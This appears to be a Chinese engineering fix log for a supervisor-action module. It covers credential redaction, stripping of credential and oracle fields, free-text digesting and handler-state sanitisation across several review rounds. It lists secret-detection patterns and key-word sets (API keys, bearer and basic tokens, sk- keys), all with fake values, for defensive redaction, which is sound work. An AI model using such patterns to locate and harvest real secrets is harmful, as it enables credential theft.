- **口径取代说明**：第十三~十六节为历史轮次记录，原样保留不重写；与现行
  实现不符的陈述以本节（及第一、三、3b、四节现行口径）为准：第十六节
  “handler 只收 `{version, action_kind, scope, evidence_refs}`（自由文本
  reason 不传）”被第五轮修复取代——现行口径为 handler 只收
  `{version, action_kind, evidence_refs}`，scope 键值同样不进 handler；
  第十六节“959/1257 行数”、第九节改动清单行号表均为第四轮代码位置，第五
  轮后行号整体偏移（现行：`validate_action` L429 / `evaluate_action`
  L512 / `execute_action` L728 / `sanitize_record` L906 /
  `_CREDENTIAL_ASSIGNMENT` L417），行号是路标、以符号为准。
- **门禁确认**：未发真实网络/教师调用、未读 `configs/.env`、未打印密钥、
  未开 network、未启用付费 API；白名单口径不变（用户 2026-12-15 16:13），
  未退回黑名单补形态（第四轮降级的文本形态仍只用于记录标注）；
  `training_eligible` 恒 False；正式导出保持关闭。

## 十八、就地修记录（第六轮：ds 验收记录层 3 契约修复，2026-12-16 03:28 FAIL 后）

> ds 验收（2026-12-16 03:28 FAIL）：动作 schema / policy / handler 隔离 /
> 定向 152 / 双模全量 852 skipped=1 / D1-D2 均通过，仅余下述 3 个记录层
> 阻断；白名单口径不变（用户 2026-12-15 16:13）：自由文本不进执行面、
> 不传 handler；记录层凭证/私有 Oracle 剥离不放松。禁止逐形态打黑名单
> 补丁——本轮以结构化归一化 + 赋值语法泛化修复，一次覆盖同类变体。

- **阻断 1（自由文本凭证残留，4 条脱敏正则/`_redact_string`）**：
  实测 8 形态漏网（值均为假值）——`api_key := FAKE123` 只脱一半（`:=`
  分隔符被拆开）、`AWS-SECRET-ACCESS-KEY=FAKEVALUE123` 原样（连字符复合
  键）、`{"api_key": "FAKEVALUE123"}` 原样（引号键）、`Authorization:
  Bearer "FAKE TOKEN 123"` 残留后半（带引号值未整体吃掉）、
  `Authorization: Basic ZmFrZTpmYWtl` 残留值（无 basic 方案）、
  `sk-proj-FAKE123456` 残留后段（多段密钥材料只吃第一段）、
  `access_key=FAKEVALUE123` 原样（`access key` 不在旧词表）、
  `expected-output=FAKE42` 原样（`expected` 族只覆盖下划线）。修法——泛
  化赋值语法（4 条模块级脱敏正则 L401–L423，全部大小写不敏感、值
  整体吃掉；值语法 `_REDACT_VALUE` L388、分隔符语法 `_REDACT_SEPARATOR` L389
  支持 `:=`/`=`/`:` 两侧可空格、引号值整体）：① `expected` + 一至多个
  `_`/`-` 连接分段（不含空格，`expected behavior: x` 类诊断文本不受影
  响）的赋值形态；② 认证方案式 `(authorization: )?(bearer|basic)
  <value>`（方案跨度 + 值整体吃掉）；③ `sk-` 多段连字符连段整体吃掉
  （如 `sk-proj-…`）；④ 凭证键赋值式＝可选引号键 + 分隔符 + 值，键为
  共享分类器 `_classify_key_segments` L1249 判定（词表 `_CREDENTIAL_KEY_SEGMENTS`
  L1174 / `_CREDENTIAL_KEY_PAIRS` L1178 / `_CREDENTIAL_TAIL_WORDS` L1185），`_`/`-`/
  空格连接等价、大小写不敏感、允许前置分段（`AWS-SECRET-ACCESS-KEY` /
  `x-api-key` / `secret-access-key` 复合键整体命中，引号键整体命中）；
  左词边界 + 核心须落在分段边 + 须赋值式，`token budget` / `secretary`
  / `validator reject` 等无赋值式正常诊断文本不误伤。
- **阻断 2（嵌套凭证字段名残留，`_CREDENTIAL_FIELD_KEYS` /
  `_forbidden_key_label`）**：实测 handler 返回嵌套 `result` 中的
  `x_api_key` / `x-api-key` / `secret_access_key` / `access_key` /
  `bearer_token` / `auth_token` / `aws_access_key_id` / `client_secret`
  / `X-API-Key` 9 个键名原样保留且 annotations 为空，与报告“递归剥离”
  声称矛盾。修法——分段归一化分类（`_forbidden_key_label` L1067、
  `_normalize_key_name` L1188、`_classify_key_segments` L1249、
  `_CREDENTIAL_KEY_SEGMENTS` L1016、`_CREDENTIAL_KEY_PAIRS` L1020）：键
  名先归一化（小写、`-`/空格转 `_`、赋值式键取名字部分），再按 `_` 分
  段判定——任一分段 ∈ {secret, password, passphrase, credential,
  credentials, authorization}，或相邻分段对 ∈ {(api,key), (access,key),
  (private,key), (secret,key), (auth,token), (bearer,token),
  (access,token), (refresh,token)}，或 `expected_` 开头，即判凭证/Oracle
  类剥离；既有 shell/patch/authority/oracle/credential 精确集合保留成员
  （既有拒绝不放宽）；剥离只产生通用类别标注（不拼原始键名）；
  `validate_action` 字段扫描（`_scan_forbidden_fields` L890）与记录层共
  用同一分类函数，口径一致（未知字段本就 fail-closed）；`token_budget`
  / `secretary` 等分段不命中者保留。
- **阻断 3（报告一致性）**：此前“原值永不落盘”声称与实测残留矛盾（阻
  断 1/2 修复后声称与代码重新对齐，§3b/§4 已按修后代码逐项对齐）；§10
  行数（模块 959 / 测试 1257 / 报告 670）与实测不符，现按第六轮完工
  `wc -l` 更新；数字更新为修后定向实测，全量预期改为 866＝700+166
  （以验收窗口实测为准，本单不跑全量）。历史轮次章节原样保留。
- **测试改动清单（无瞒报）**：本轮新增 14 项（均
  `TestRound6Regressions`，tests/test_supervisor_actions.py L1439 起；
  定向 152→166）：阻断 1 八形态 8 项（`test_redact_say_colon_equals_
  assignment` L1468、`test_redact_hyphen_env_compound_key` L1472、
  `test_redact_json_quoted_key_and_value` L1477、
  `test_redact_bearer_quoted_value_whole` L1482、
  `test_redact_basic_scheme_value` L1487、`test_redact_sk_multi_segment_
  key` L1492、`test_redact_access_key_assignment` L1496、
  `test_redact_expected_hyphen_oracle_assignment` L1500），验收未列同类
  变体 2 项（`test_redact_client_secret_say_quoted_variant` L1507，
  `Client-Secret := 'FAKECS99'`；`test_redact_quoted_hyphen_api_key_json_
  variant` L1511，`"x-api-key": "FAKEAK42"`——证明泛化而非字面补丁），
  不误伤对照 1 项（`test_normal_diagnostic_wording_not_redacted` L1517，
  `token budget` / `secretary` / `validator reject` 不脱敏、无标注）；
  阻断 2 九键名 1 项（`test_strip_nested_credential_key_forms_all_nine`
  L1542，subTest × 9，断言假值与键名均不出现在 `sanitize_record` 结果、
  annotations 非空且为通用类别），不误剥对照 1 项
  （`test_strip_keeps_non_credential_fields` L1551，`token_budget` /
  `secretary` / `calls_remaining` 原样保留、无标注），validate/记录层
  口径一致回归 1 项（`test_validate_shares_credential_key_classifier`
  L1563，嵌套 `x-api-key` 字段名被 validate_action 拒绝）。改写既有
  0、跳过 0、放宽 0（既有 152 项只增不减不放宽）；全部模拟 handler /
  隔离 state，无真实 Store/网络/模型调用，值均为假值。
- **数字对齐**：定向 166（2026-12-16 第六轮实测，常模与 `-O` 模均
  OK、skipped=0）；全量预期 866＝700+166（以验收窗口实测为准，本单不
  跑全量）；行数实测（第六轮完工 `wc -l`）：模块 1125 行、测试 1575
  行、本报告 885 行。
- **门禁确认**：未发真实网络/教师调用、未读 `configs/.env`、未打印密
  钥、未开 network、未启用付费 API；白名单口径不变（用户 2026-12-15
  16:13），自由文本仍不进执行面/不传 handler，记录层凭证/私有 Oracle
  剥离不放松（本轮只补全两套机制的泛化修复：脱敏覆盖为旧 5 条的超集、
  字段名精确集合保留成员，均为收紧非放宽）；`training_eligible` 恒
  False；正式准入、训练准入与正式导出保持关闭。

## 十九、就地修记录（第八轮：06:11 + 07:19 阻断合并后统一分类器修复，2026-12-16）

> 合并验收背景：第七轮实现 rc=0 但未改任何文件（定向仍 166、本报告仍 885
> 行），06:11 阻断原样存在；07:19 ds 验收其余全过（定向 166 双模 OK、全量
> 双模各 866 OK skipped=1、D1/D2 6 OK、白名单契约/handler 隔离过），仅余
> 记录层脱敏一类阻断。白名单口径不变（用户 2026-12-15 16:13）：自由文本
> 不进执行面、不传 handler；记录层凭证/私有 Oracle 剥离不放松。禁止逐形
> 态打补丁、禁止只往正则/集合里加名字——本轮以一套分段分类器两处共用，
> 一次覆盖同类变体。

- **阻断 A（06:11，后缀分段赋值式）**：`aws_access_key_id=` /
  `password_hash=` / `client_secret_id=` / `x-api-key-id=` / `api_key_id=`
  / `access_key_id=` / `secret_value=` / `authorization_header=` /
  `access_token_id=`——旧正则要求凭证核心落在键尾，核心在中/后缀位置不
  命中，假值原样落入 `sanitize_record` 与 `execute_action` 回执，
  annotations 空或只有标注未脱敏。
- **阻断 B（07:19，裸核心与驼峰）**：`secret=`（旧核心词表无裸
  `secret`）、`mySecret=`（驼峰不分段）、`{"secret": "..."}`——假值原样
  残留。
- **阻断 C（07:19，认证方案）**：`Authorization: Token <v>` /
  `Authorization: ApiKey <v>`——旧方案正则只认 Bearer/Basic，经通用赋值
  式只吃掉方案词、残留原值。
- **阻断 D（07:19，嵌套字段名）**：handler 返回 `{'result':
  {'session_token': v, 'api_token': v}}` 两键未剥离（旧对集无
  (session,token)/(api,token)），annotations 空。
- **第七轮未落地披露**：第七轮实现 rc=0 但未改任何文件（定向 166、报告
  885 行均未变），上述阻断均按修前代码状态复现；本轮为实际落地轮。
- **本轮修法（统一分段分类器，一套两处共用）**：
  1. 唯一分段分类器 `_classify_key_segments`（配套
     `_key_segment_spans` / `_split_key_segments` /
     `_key_name_without_assignment`）：键名先分段——`_`/`-`/空格与驼峰
     边界等价（`mySecret`→my,secret；`apiKey`→api,key；
     `sessionToken`→session,token；`myAPIKey`→my,api,key 类缩写边界
     同覆盖）；判定规则：任一分段 ∈ {secret,password,passphrase,
     credential,credentials,authorization}，或相邻对 ∈ {(api,key),
     (access,key), (private,key), (secret,key)}，或 token/bearer 出现
     于非首分段位置、或为唯一分段（覆盖 session_token/api_token/
     refresh_token_id/裸 token；token_budget 中 token 在首位且非唯一 →
     不命中，secretary 为完整单分段 ≠ secret → 不命中），或 expected
     为首分段且后随至少一分段（私有 Oracle，既有口径）；旧固定 token
     对（auth/bearer/access/refresh + token）全部被位置规则吸收。字段名
     剥离（`_forbidden_key_label` / `_normalize_key_name`，validate 与
     记录层共用）与自由文本脱敏调用同一分类函数，不再维护两套词表；既有
     精确集合成员不放松。
  2. 自由文本改为「候选赋值式捕获 + 分类器判定」（
     `_CREDENTIAL_ASSIGNMENT` / `_classified_assignment_start` /
     `_redact_string`）：正则只捕获候选键（可选引号包裹、分段以
     `_`/`-`/空格/驼峰连接）+ 分隔符（`:=`/`=`/` :`，两侧可有空格）+
     值（带引号整段含空格吃完，无引号 `\S+`；JSON 内嵌同样覆盖），命中
     分类才整体替换为 `[REDACTED]`（自首个命中分段起；空格连接不吞键前
     正常词，如 `retry with api_key=...` 只脱敏赋值段）并产生通用
     annotation；`sk-` 密钥材料既有形态（`_SK_KEY_MATERIAL`）继续脱敏。
  3. 认证方案：`Authorization` 头赋值按「方案词 + 值」整体吃完
     （`_AUTH_SCHEME_ASSIGNED`），方案词为 HTTP auth-scheme 封闭词表
     （Bearer/Basic/Token/ApiKey/Api-Key/Api_Key/Digest，大小写不敏感），
     该形态在候选赋值式之前处理，避免只吃方案词；裸 Bearer/Basic + 值
     既有形态保留（`_BARE_AUTH_SCHEME`）；`token budget` 等无赋值正常
     文本不脱敏、不标注。
  4. 不误伤：`token_budget=` / `secretary=` / `token budget` /
     `validator reject` 等既有用例不脱敏、不标注、不剥离；
     `calls_remaining` 等正常字段保留（既有用例 + 本轮对照）。
- **测试改动清单（无瞒报）**：本轮新增 12 项（均
  `TestRound8Regressions`，tests/test_supervisor_actions.py 尾部，紧接
  `TestRound6Regressions` 之后；定向 166→178）：阻断 A 实测 1 项
  （`test_redact_suffix_key_forms`，subTest × 9，06:11 九形态全列），
  阻断 B 3 项（`test_redact_bare_secret_assignment` /
  `test_redact_camel_case_secret_assignment` /
  `test_redact_json_quoted_bare_secret`），阻断 C 2 项
  （`test_redact_authorization_token_scheme` /
  `test_redact_authorization_apikey_scheme`），阻断 D 嵌套 1 项
  （`test_strip_nested_token_suffix_fields`，session_token/api_token 两
  键），JSON 内嵌后缀形态 1 项（`test_redact_json_embedded_suffix_key`，
  `{"access_token_id": "..."}`），验收未列同类变体 1 项
  （`test_redact_same_class_variants`，subTest × 4：`csrf_token=` /
  `myApiKey=` / `{"sessionToken": "..."}` / `refresh_token_id=`），不
  误伤对照 1 项（`test_assignment_no_false_positive_on_normal_words`，
  `token_budget=` / `secretary=` 赋值式不脱敏、无标注），
  `execute_action` 回执路径 2 项（
  `test_execute_receipt_redacts_camel_secret_in_reason` /
  `test_execute_receipt_strips_nested_token_fields`，断言假值不出现在
  回执、annotations 非空、`training_eligible` False）；新增项均断言假值
  不出现在 `sanitize_record` 与 `execute_action` 回执且 annotations
  非空。改写既有 0、跳过 0、放宽 0（既有 166 项只增不减不放宽）；全部
  模拟 handler / 隔离 state，无真实 Store/网络/模型调用，值均为假值。
- **数字对齐**：定向 178（2026-12-16 第八轮实测，常模与 `-O` 模均
  OK、skipped=0）；全量预期 878＝700+178（以验收窗口实测为准，本单不
  跑全量）；行数实测（第八轮完工 `wc -l`）：模块 1220 行、测试 1723
  行、本报告 997 行。
- **门禁确认**：未发真实网络/教师调用、未读 `configs/.env`、未打印密
  钥、未开 network、未启用付费 API；白名单口径不变（用户 2026-12-15
  16:13），自由文本仍不进执行面/不传 handler，记录层凭证/私有 Oracle
  剥离不放松（本轮只收紧同类覆盖：分段分类器为旧规则超集、自由文本脱敏
  为旧模式超集、字段名精确集合保留成员，均为收紧非放宽）；
  `training_eligible` 恒 False；正式准入、训练准入与正式导出保持关闭。

## 二十、记录层自由文本不落盘（用户 2026-12-16 10:07 决定，第十一轮落地）

- **决定**：记录层自由文本不落盘、只存 sha256 digest + 长度 + 通用分类
  标注；脱敏形态不再是验收阻断面，不得退回逐形态脱敏修补；既有脱敏/分类
  函数保留作纵深防御与类别判定。
- **改造点（第十一轮已落地，本轮不改代码）**：新增 `_free_text_summary`
  （digest/length/label，label 为 credential-like/forbidden-form/free-text
  通用类别、不含原文片段）；`sanitize_record` 对 reason、scope 值、result
  内字符串、reasons 一律摘要化，`evidence_refs` 只保留 64 位十六进制摘要
  形态、其余摘要，action_kind/decision/source/version/handback 仅枚举/常量
  内原样保留否则摘要，`training_eligible` 强制 False，顶层白名单外字段仍
  剥离、禁止字段名递归剥离不放松；annotation 不回显 marker/label/key 原文，
  只留通用类别；validate/evaluate 的 problems/reasons 不再回显用户值、只留
  字段名与期望形态；execute_action handler 入参仍只有 version/action_kind/
  evidence_refs，自由文本不进执行面、不传 handler（白名单口径，用户
  2026-12-15 16:13，不变）。
- **哨兵证明方式**：第十一轮新增 8 项哨兵回归（唯一哨兵字符串注入顶层
  reason、scope 值、嵌套 result、handlerless ESCALATE_HUMAN 的 result、
  含凭证赋值形态的 reason、scope 越界 deny 回执等路径），断言哨兵不出现在
  `json.dumps(receipt)` 中、对应摘要 digest/length 正确、handler 入参不含
  哨兵；报告不含哨兵原文。
- **数字**：定向 186 项（常模与 `-O` 模均 OK，协调者 2026-12-16 实测；
  186＝第八轮 178＋第十一轮新增 8，第十轮实现超时未落地、条数不变）；
  全量双模/D1/D2 以验收窗口实测为准，本单不跑全量；行数实测：模块 1382
  行、测试 1914 行、报告 1038 行（本节追加后 `wc -l` 实测值）。
- **测试改写说明**：既有「原文保留」类断言按摘要口径改写（digest 与
  sha256 一致、length 一致、label 存在、原文 not in repr(record)）；非此类
  断言不放宽；前八轮 fail-open 修复不回退。
- **门禁确认**：未发真实网络/教师调用、未读 `configs/.env`、未开 network、
  未启用付费 API；`training_eligible` 恒 False；正式准入、训练准入与正式
  导出保持关闭；模拟不冒充真实。

## 二十一、就地修记录（第十三/十四/十五轮：记录层自由文本残留面结构化修复，2026-12-16）

- **第十三轮 5 阻断（ds 2026-12-16 15:02 FAIL；当时定向 186 OK、全量双模各 886 OK skipped=1、D1/D2 6 OK）与结构化修法**：
  1. handler 第二入参 state 原样传入 → 改传净化副本（字符串一律摘要，仅 64 位十六进制摘要形态与封闭枚举常量原样保留，数字/布尔/None 原样，list/tuple/dict 递归，非白名单键 sha256 别名化；调用方原 state 对象不可变）；
  2. annotation 原文落盘 → 每项若不在封闭通用标签集内一律改摘要 dict，内部生成的通用标签保持原样；
  3. 字典键原文落盘 → 所有净化路径（result、scope、异常 details、state 副本）只允许封闭白名单键名原样保留，其余一律 `sha256:<hex>` 别名（不含原文、不回显长度）；禁止字段名递归剥离不放松；
  4. 异常 details 键泄漏 → 第 3 项覆盖，并有本轮回归测试证明；
  5. 非法 action_kind 原文回显 → evaluate_action 返回值中一律非可逆摘要，合法 11 kind 不变，deny 且 handler 零调用不变。
  修法为封闭词表的结构化净化，非逐形态脱敏补丁；未给 state 开受信豁免。
- **第十三/十四轮超时与补齐三符号**：第十三轮（2026-12-16 16:34）与第十四轮（18:14）impl 均超时 rc=124；第十四轮已补齐 `_GENERIC_ANNOTATION_LABELS:532`、`_sanitize_key_name:556`、`_sanitize_state_for_handler:596`（模块 1563 行）；冲突断言清理、回归类与本节未落地。
- **更正第二十节表述**（只追加更正记录，原文不改）：第二十节「execute_action handler 入参仍只有 version/action_kind/evidence_refs」更正为：handler 有两个入参，第一入参为结构化子集 {version, action_kind, evidence_refs}，第二入参为 state 的**净化副本**（字符串一律摘要、非白名单键 sha256 别名化、不按引用传递）；自由文本仍不进执行面、不传 handler。
- **冲突断言改写清单（本轮 5 处；其余测试不动、不删、不放宽）**：
  1. tests:697 test_recommend_promotion_records_only_no_promote：期望 result 键由 'recommendation_recorded' 改 sha256 别名（hashlib 现算），值 True 不变；
  2. tests:1388 test_strip_nested_credential_key_variants：expected_output/Expected-Output 值 '42'/'43' 改长哨兵串 oracle-expected-sentinel-42 / oracle-expected-sentinel-43（短数字会偶然出现在别名 hex 子串中，assertNotIn 无效），其余不变；
  3. tests:1415 test_strip_keeps_counter_fields：token_count 期望改 sha256 别名，值 7 不变；calls_remaining/tokens_remaining/status 不变；
  4. tests:1606 test_strip_keeps_non_credential_fields：token_budget/secretary 期望改 sha256 别名，值不变；calls_remaining/status 不变；
  5. tests:628 test_retry_executed_via_handler：handler 第二入参为净化副本（第十三轮阻断 1 口径），期望 state['batch_id'] 由 'B1' 改 _expected_summary('B1')。
- **结构键入白名单理由**：status/attempt/note 是模块 schema 结构词表（result/envelope 固定结构），封闭集，故入 `_RESULT_KNOWN_KEYS`；调用方自由键名（token_count/token_budget/secretary/recommendation_recorded 等）不加，仍一律 sha256 别名化。
- **定向实测数字**：常模 192 OK（skipped=0），`-O` 模 192 OK；192 = 既有 186 + 新增 6（TestRound13SentinelClosure：state 第二入参 / annotation / result 键 / scope 键 / 异常 details / 非法 action_kind，哨兵为 uuid4 hex 动态生成，断言不出现在 json.dumps(所见入参/回执/sanitize 输出/evaluate 输出, default=str)）；全量双模 / D1/D2 以验收窗口实测为准，本单不跑全量。
- **行数实测（wc -l）**：模块 1566 行、测试 2002 行、本报告 1060 行（本节追加后实测）。
- **门禁确认**：未发真实网络/教师调用、未读 `configs/.env`、未开 network、未启用付费 API；口径无新增放宽（结构键为 schema 词表增补，调用方键名仍哈希化，Validator/认证/证据/准入标准未动）；`training_eligible` 恒 False；正式准入、训练准入与正式导出保持关闭。
